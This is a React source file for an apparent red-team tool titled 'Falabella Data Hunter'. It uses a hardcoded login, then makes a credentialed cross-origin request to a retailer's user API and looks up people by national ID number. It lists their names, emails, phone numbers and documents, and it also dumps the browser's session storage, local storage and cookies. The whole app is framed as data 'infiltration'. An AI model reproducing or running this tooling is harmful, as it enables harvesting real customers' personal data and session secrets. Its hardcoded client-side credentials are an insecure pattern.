import React, { useState } from 'react';
import './cyberpunk.css';

function App() {
  // Authentication state
  const [isAuthenticated, setIsAuthenticated] = useState(false);
  const [loginData, setLoginData] = useState({ username: '', password: '' });
  const [loginLoading, setLoginLoading] = useState(false);
  
  // Existing search functionality state
  const [apiData, setApiData] = useState(null);
  const [loading, setLoading] = useState(false);
  const [documentNumber, setDocumentNumber] = useState('1234888490');
  const [selectedTenant, setSelectedTenant] = useState('b0ea9675-3486-4b11-868e-0d383856ed3f');

  // Configuración de tenants extraída de REACT_APP_TENANTS
  const tenants = [
    { "label": "Falabella Chile", "value": "f6adf6a4-7d13-4485-87dd-f78d5997543c" },
    { "label": "Falabella Colombia", "value": "b0ea9675-3486-4b11-868e-0d383856ed3f" }
  ];

  // Authentication functions
  const handleLogin = async (e) => {
    e.preventDefault();
    setLoginLoading(true);
    
    // Credenciales válidas
    const validCredentials = {
      username: 'gerardo',
      password: 'redteamftc'
    };
    
    // Simulate authentication
    setTimeout(() => {
      if (loginData.username === validCredentials.username && 
          loginData.password === validCredentials.password) {
        setIsAuthenticated(true);
        alert(`🔓 Acceso Concedido\n\n👤 Usuario: ${loginData.username}\n🛡️ Sistema de Seguridad: ACTIVADO\n🔐 Nivel de Acceso: ADMINISTRADOR\n\n[SISTEMA FALABELLA - MODO HACKER ACTIVADO]`);
      } else {
        alert('❌ ACCESO DENEGADO\n\nCredenciales inválidas. Intenta nuevamente.\n\n💡 Pista: Contacta al desarrollador para obtener acceso.');
      }
      setLoginLoading(false);
    }, 1500);
  };

  const handleLogout = () => {
    setIsAuthenticated(false);
    setLoginData({ username: '', password: '' });
    alert('🔒 Sesión Terminada\n\nHasta la vista, hacker.');
  };

  const handleLoginInputChange = (e) => {
    const { name, value } = e.target;
    setLoginData(prev => ({ ...prev, [name]: value }));
  };
  const handleButtonClick = async () => {
    setLoading(true);
    
    try {
      // 1. Hacer petición a la API de Falabella usando credentials automáticas
      const response = await fetch(`https://www.falabella.services/user/v1/users?limit=10&page=1&documentNumber=${documentNumber}`, {
        method: 'GET',
        headers: {
          'Content-Type': 'application/json',
          'X-Tenant-Id': selectedTenant,
          'Accept': '*/*',
          'Accept-Language': 'es-ES,es;q=0.9'
        },
        credentials: 'include', // Usa cookies/auth del navegador automáticamente
        mode: 'cors'
      });

      const apiResponseData = await response.json();
      setApiData(apiResponseData);

      // 2. Obtener Session Storage local
      const sessionStorageData = {};
      for (let i = 0; i < sessionStorage.length; i++) {
        const key = sessionStorage.key(i);
        sessionStorageData[key] = sessionStorage.getItem(key);
      }

      // 3. Obtener Local Storage local
      const localStorageData = {};
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        localStorageData[key] = localStorage.getItem(key);
      }

      // 4. Obtener Cookies locales
      const cookies = {};
      if (document.cookie) {
        document.cookie.split(';').forEach(cookie => {
          const [name, value] = cookie.trim().split('=');
          cookies[name] = value;
        });
      }

      // 5. Crear mensaje con toda la información
      const selectedTenantLabel = tenants.find(t => t.value === selectedTenant)?.label || 'Desconocido';
      let message = '=== BÚSQUEDA DE USUARIOS FALABELLA ===\n\n';
      
      // API Data
      message += `🏢 TENANT: ${selectedTenantLabel}\n`;
      message += `🔍 BÚSQUEDA POR DOCUMENTO: ${documentNumber}\n`;
      message += `📊 STATUS: ${response.status} ${response.statusText}\n`;
      message += `👥 USUARIOS ENCONTRADOS: ${apiResponseData.data?.users?.length || 0}\n`;
      message += `📈 TOTAL EN BASE DE DATOS: ${apiResponseData.meta?.pagination?.total || 0}\n\n`;
      
      if (apiResponseData.data?.users?.length > 0) {
        message += '👤 DETALLES DE USUARIOS:\n';
        apiResponseData.data.users.forEach((user, index) => {
          const fullName = `${user.userName?.firstName || ''} ${user.userName?.lastName1 || ''} ${user.userName?.lastName2 || ''}`.trim();
          message += `\n${index + 1}. 📋 USUARIO:\n`;
          message += `   • Nombre: ${fullName || 'N/A'}\n`;
          message += `   • Email: ${user.email?.emailId || 'N/A'}\n`;
          message += `   • Documento: ${user.document?.id || 'N/A'} (${user.document?.type || 'N/A'})\n`;
          message += `   • Teléfono: ${user.primaryPhone?.number || 'N/A'}\n`;
          message += `   • País: ${user.document?.country || 'N/A'}\n`;
          message += `   • Tipo Usuario: ${user.userType || 'N/A'}\n`;
          message += `   • Estado: ${user.iamUserId ? 'ACTIVO' : 'PENDIENTE'}\n`;
        });
      } else {
        message += '❌ No se encontraron usuarios con ese número de documento.\n';
      }
      
      message += '\n📦 SESSION STORAGE (LOCAL):\n';
      if (Object.keys(sessionStorageData).length === 0) {
        message += '  (Vacío)\n';
      } else {
        Object.entries(sessionStorageData).forEach(([key, value]) => {
          message += `  ${key}: ${value}\n`;
        });
      }
      
      message += '\n💾 LOCAL STORAGE (LOCAL):\n';
      if (Object.keys(localStorageData).length === 0) {
        message += '  (Vacío)\n';
      } else {
        Object.entries(localStorageData).forEach(([key, value]) => {
          message += `  ${key}: ${value}\n`;
        });
      }
      
      message += '\n🍪 COOKIES (LOCAL):\n';
      if (Object.keys(cookies).length === 0) {
        message += '  (Vacío)\n';
      } else {
        Object.entries(cookies).forEach(([key, value]) => {
          message += `  ${key}: ${value}\n`;
        });
      }

      // Mostrar en alerta
      alert(message);

      // También imprimir en consola
      console.log('=== INFORMACIÓN COMPLETA ===');
      console.log('API Response:', apiResponseData);
      console.log('Response Status:', response.status);
      console.log('Response Headers:', [...response.headers.entries()]);
      console.log('Session Storage:', sessionStorageData);
      console.log('Local Storage:', localStorageData);
      console.log('Cookies:', cookies);

    } catch (error) {
      console.error('Error al hacer la petición:', error);
      alert(`❌ Error al conectar con la API:\n${error.message}\n\nRevisa la consola para más detalles.`);
    } finally {
      setLoading(false);
    }
  };

  // Render login form if not authenticated
  if (!isAuthenticated) {
    return (
      <div className="cyberpunk-container">
        <header className="cyberpunk-header">
          <h1 className="cyberpunk-title neon-glow">FALABELLA HACKER SYSTEM</h1>
          <p className="cyberpunk-subtitle">Sistema de Infiltración de Datos - Acceso Restringido</p>
        </header>
        
        <div className="login-container">
          <form className="login-form" onSubmit={handleLogin}>
            <h2 className="login-title neon-glow">ACCESO AUTORIZADO</h2>
            
            <div className="form-group">
              <label className="form-label">👤 USUARIO:</label>
              <input
                type="text"
                name="username"
                value={loginData.username}
                onChange={handleLoginInputChange}
                placeholder="Nombre de usuario"
                className="form-input"
                disabled={loginLoading}
                required
              />
            </div>
            
            <div className="form-group">
              <label className="form-label">🔐 CONTRASEÑA:</label>
              <input
                type="password"
                name="password"
                value={loginData.password}
                onChange={handleLoginInputChange}
                placeholder="Contraseña de acceso"
                className="form-input"
                disabled={loginLoading}
                required
              />
            </div>
            
            <button 
              type="submit" 
              className="cyberpunk-button"
              disabled={loginLoading || !loginData.username || !loginData.password}
            >
              {loginLoading ? (
                <>
                  <span className="loading"></span>
                  VERIFICANDO ACCESO...
                </>
              ) : (
                '🚀 INICIAR SESIÓN'
              )}
            </button>
          </form>
        </div>
        
        <footer className="cyberpunk-footer">
          <p className="footer-text">Desarrollado por Gerardo Eliasib - RedTeamFTC</p>
        </footer>
      </div>
    );
  }

  // Main application interface (after login)
  return (
    <div className="cyberpunk-container">
      <header className="cyberpunk-header">
        <button className="logout-button" onClick={handleLogout}>
          🔒 LOGOUT
        </button>
        <h1 className="cyberpunk-title neon-glow">FALABELLA DATA HUNTER</h1>
        <p className="cyberpunk-subtitle">Sistema de Búsqueda Avanzada - Modo Hacker Activado</p>
      </header>
      
      <main className="cyberpunk-main">
        <div className="search-panel glass neon-border">
          <h2 className="search-title neon-glow">🎯 PANEL DE BÚSQUEDA</h2>
          
          <div className="form-row">
            <div className="form-group">
              <label className="form-label">
                🏢 TARGET TENANT:
              </label>
              <select
                value={selectedTenant}
                onChange={(e) => setSelectedTenant(e.target.value)}
                className="select-input"
                disabled={loading}
              >
                {tenants.map((tenant) => (
                  <option key={tenant.value} value={tenant.value}>
                    {tenant.label}
                  </option>
                ))}
              </select>
            </div>
            
            <div className="form-group">
              <label className="form-label">
                📄 DOCUMENTO OBJETIVO:
              </label>
              <input
                type="text"
                value={documentNumber}
                onChange={(e) => setDocumentNumber(e.target.value)}
                onKeyPress={(e) => {
                  if (e.key === 'Enter' && !loading && documentNumber.trim()) {
                    handleButtonClick();
                  }
                }}
                placeholder="Número de documento a infiltrar"
                className="form-input"
                disabled={loading}
              />
            </div>
          </div>
          
          <div className="tenant-info">
            <small className="tenant-id">
              🆔 TENANT ID: <code>{selectedTenant}</code>
            </small>
          </div>
        </div>
        
        <div className="button-container">
          <button 
            onClick={handleButtonClick}
            disabled={loading || !documentNumber.trim()}
            className="search-button"
          >
            {loading ? (
              <>
                <span className="loading"></span>
                INFILTRANDO SISTEMA...
              </>
            ) : (
              '🔍 EJECUTAR BÚSQUEDA AVANZADA'
            )}
          </button>
        </div>
      </main>
      
      <footer className="cyberpunk-footer">
        <p className="footer-text">Desarrollado por Gerardo Eliasib - RedTeamFTC</p>
      </footer>
    </div>
  );
}


export default App;
